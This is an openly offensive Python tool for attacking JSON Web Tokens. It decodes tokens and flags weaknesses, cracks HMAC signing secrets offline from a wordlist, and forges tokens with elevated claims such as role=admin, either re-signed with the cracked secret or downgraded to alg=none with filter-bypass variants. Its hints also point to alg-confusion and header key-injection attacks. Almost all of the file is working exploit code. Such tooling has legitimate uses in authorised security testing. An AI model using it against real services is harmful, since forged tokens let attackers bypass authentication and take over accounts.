#!/usr/bin/env python3
"""jwt_inspector.py - decode, attack-check and forge JSON Web Tokens (HS256/384/512 + none).

Subcommands
    decode  TOKEN                         show header, payload, timestamps, red flags
    crack   TOKEN -w WORDLIST             find the HMAC secret offline
    forge   TOKEN --set role=admin [--secret S | --none] [--alg HS256]
                                          rewrite claims and re-sign (or alg=none)

Examples
    python3 jwt_inspector.py decode eyJhbGciOi...
    python3 jwt_inspector.py crack  eyJhbGciOi... -w rockyou.txt
    python3 jwt_inspector.py forge  eyJhbGciOi... --set role=admin --secret sunshine
    python3 jwt_inspector.py forge  eyJhbGciOi... --set role=admin --none

No third-party dependencies. Crack speed is ~1M candidates/min in pure Python;
use hashcat -m 16500 for big wordlists.
"""
from __future__ import annotations

import argparse
import base64
import binascii
import hashlib
import hmac
import json
import sys
import time
from datetime import datetime, timezone

ALGS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}


def b64d(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def b64e(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def split(token: str):
    parts = token.strip().split(".")
    if len(parts) != 3:
        raise ValueError(f"expected 3 dot-separated parts, got {len(parts)} "
                         "(5 parts = JWE, an encrypted token: not handled here)")
    try:
        header = json.loads(b64d(parts[0]))
        payload = json.loads(b64d(parts[1]))
    except (binascii.Error, json.JSONDecodeError, UnicodeDecodeError) as e:
        raise ValueError(f"not a JWT: {e}") from e
    return parts, header, payload


def sign(alg: str, secret: bytes, signing_input: bytes) -> str:
    return b64e(hmac.new(secret, signing_input, ALGS[alg]).digest())


def cmd_decode(token: str) -> int:
    parts, header, payload = split(token)
    print("header :", json.dumps(header))
    print("payload:", json.dumps(payload, indent=2))
    for k in ("iat", "nbf", "exp"):
        if isinstance(payload.get(k), (int, float)):
            print(f"  {k} = {datetime.fromtimestamp(payload[k], timezone.utc).isoformat()}")
    alg = header.get("alg", "?")
    notes = []
    if alg.lower() == "none":
        notes.append("alg=none: signature not checked if the server accepts it")
    if alg in ALGS:
        notes.append(f"{alg} (shared secret): try `crack` with a wordlist")
    if alg.startswith(("RS", "ES", "PS")):
        notes.append(f"{alg} (public key): try alg confusion RS->HS with the public key as HMAC secret")
    for k in ("kid", "jku", "x5u", "jwk"):
        if k in header:
            notes.append(f"header has '{k}': check for path traversal/SQLi (kid) or key injection (jku/x5u/jwk)")
    if "exp" not in payload:
        notes.append("no exp claim: token never expires")
    if parts[2] == "":
        notes.append("empty signature")
    for n in notes:
        print("  !", n)
    return 0


def cmd_crack(token: str, wordlist: str) -> int:
    parts, header, _ = split(token)
    alg = header.get("alg")
    if alg not in ALGS:
        print(f"alg {alg!r} is not HMAC; nothing to crack", file=sys.stderr)
        return 2
    target = parts[2]
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    t0, n = time.time(), 0
    try:
        with open(wordlist, "rb") as fh:
            for line in fh:
                n += 1
                cand = line.rstrip(b"\r\n")
                if hmac.compare_digest(sign(alg, cand, signing_input), target):
                    print(f"[+] secret found after {n} candidates ({time.time() - t0:.1f}s): "
                          f"{cand.decode(errors='replace')}")
                    return 0
    except OSError as e:
        print(f"cannot read wordlist: {e}", file=sys.stderr)
        return 2
    print(f"[-] not found in {n} candidates ({time.time() - t0:.1f}s)")
    return 1


def parse_value(v: str):
    try:
        return json.loads(v)          # numbers, true/false/null, quoted strings, objects
    except json.JSONDecodeError:
        return v


def cmd_forge(token: str, sets: list[str], secret: str | None, none: bool, alg: str | None) -> int:
    _, header, payload = split(token)
    for s in sets:
        if "=" not in s:
            print(f"bad --set {s!r}; use key=value", file=sys.stderr)
            return 2
        k, v = s.split("=", 1)
        payload[k] = parse_value(v)
    if none:
        header = {**header, "alg": "none"}
        h = b64e(json.dumps(header, separators=(",", ":")).encode())
        p = b64e(json.dumps(payload, separators=(",", ":")).encode())
        print(f"{h}.{p}.")
        print("(variants to try if rejected: alg 'None'/'NONE'/'nOnE', or keep the old signature)",
              file=sys.stderr)
        return 0
    if secret is None:
        print("need --secret or --none", file=sys.stderr)
        return 2
    alg = alg or header.get("alg", "HS256")
    if alg not in ALGS:
        print(f"can only sign HMAC algs {list(ALGS)}", file=sys.stderr)
        return 2
    header = {**header, "alg": alg}
    h = b64e(json.dumps(header, separators=(",", ":")).encode())
    p = b64e(json.dumps(payload, separators=(",", ":")).encode())
    print(f"{h}.{p}.{sign(alg, secret.encode(), f'{h}.{p}'.encode())}")
    return 0


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0])
    sub = ap.add_subparsers(dest="cmd", required=True)
    d = sub.add_parser("decode")
    d.add_argument("token")
    c = sub.add_parser("crack")
    c.add_argument("token")
    c.add_argument("-w", "--wordlist", required=True)
    f = sub.add_parser("forge")
    f.add_argument("token")
    f.add_argument("--set", action="append", default=[], metavar="KEY=VALUE")
    f.add_argument("--secret")
    f.add_argument("--none", action="store_true")
    f.add_argument("--alg")
    a = ap.parse_args(argv)
    try:
        if a.cmd == "decode":
            return cmd_decode(a.token)
        if a.cmd == "crack":
            return cmd_crack(a.token, a.wordlist)
        return cmd_forge(a.token, a.set, a.secret, a.none, a.alg)
    except ValueError as e:
        print(f"error: {e}", file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
